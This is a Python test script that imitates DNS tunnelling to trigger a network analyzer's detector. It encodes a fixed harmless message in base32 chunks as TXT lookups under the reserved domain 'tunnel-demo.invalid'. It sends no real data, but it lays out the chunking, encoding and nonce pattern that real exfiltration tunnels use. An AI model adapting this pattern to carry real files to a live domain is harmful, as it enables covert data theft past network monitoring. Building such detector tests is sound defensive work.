"""
DNS tunnel demo: hide a harmless test message in DNS lookups, the way tunnelling tools do.

    python dns_tunnel_demo.py                      40 lookups, one every 0.5 s, to your normal DNS server
    python dns_tunnel_demo.py --server 1.1.1.1

The message is cut into chunks, each encoded in base32 and sent as a lookup of a name such as
    07.krugs4zanfzsaylon5ygk3djnzrsa5dfon2c4ijb.....tunnel-demo.invalid  (type TXT)
".invalid" is reserved and can never exist, so the DNS server just answers "no such domain": no data reaches
anybody. Run it while the analyzer or monitor captures; expected alert: "Possible DNS tunnel to
tunnel-demo.invalid ... by python.exe".
"""
import argparse
import base64
import os
import random
import socket
import struct
import subprocess
import time

BASE = "tunnel-demo.invalid"
MESSAGE = ("This is a harmless test of the network analyzer's DNS tunnelling detector. Real tunnels hide stolen "
           "files or commands this way, one chunk per lookup. ") * 3


def system_dns_server():
    """The first IPv4 DNS server Windows uses, or 1.1.1.1."""
    try:
        out = subprocess.run(["powershell", "-NoProfile", "-Command",
                              "(Get-DnsClientServerAddress -AddressFamily IPv4 | Where-Object ServerAddresses)"
                              "[0].ServerAddresses[0]"], capture_output=True, text=True, timeout=10).stdout.strip()
        socket.inet_aton(out)
        return out
    except Exception:
        return "1.1.1.1"


def query(name, qtype=16):
    """A DNS query packet (type 16 = TXT) for name."""
    header = struct.pack(">HHHHHH", random.randrange(65536), 0x0100, 1, 0, 0, 0)     # recursion desired
    qname = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00"
    return header + qname + struct.pack(">HH", qtype, 1)


def main():
    ap = argparse.ArgumentParser(description="Harmless DNS tunnel imitation for testing")
    ap.add_argument("--server", default=None, help="DNS server (default: the one Windows uses)")
    ap.add_argument("--count", type=int, default=40)
    ap.add_argument("--gap", type=float, default=0.5, help="seconds between lookups")
    args = ap.parse_args()
    server = args.server or system_dns_server()
    data = base64.b32encode(MESSAGE.encode()).decode().rstrip("=").lower()
    chunk = 50                                      # 2 labels of 25-50 characters per lookup, like real tools
    print(f"Sending {args.count} lookups under {BASE} to {server} (a reserved name: nothing is delivered).")
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(2)
        for i in range(args.count):
            piece = data[(i * chunk) % len(data):][:chunk] or data[:chunk]
            piece += os.urandom(4).hex()            # real tunnels add a nonce so names never repeat
            name = f"{i:02d}.{piece[:len(piece) // 2]}.{piece[len(piece) // 2:]}.{BASE}"
            s.sendto(query(name), (server, 53))
            try:
                s.recvfrom(512)
            except socket.timeout:
                pass
            time.sleep(args.gap)
    print("Done. Now look for the dns_tunnel finding or alert.")


if __name__ == "__main__":
    main()
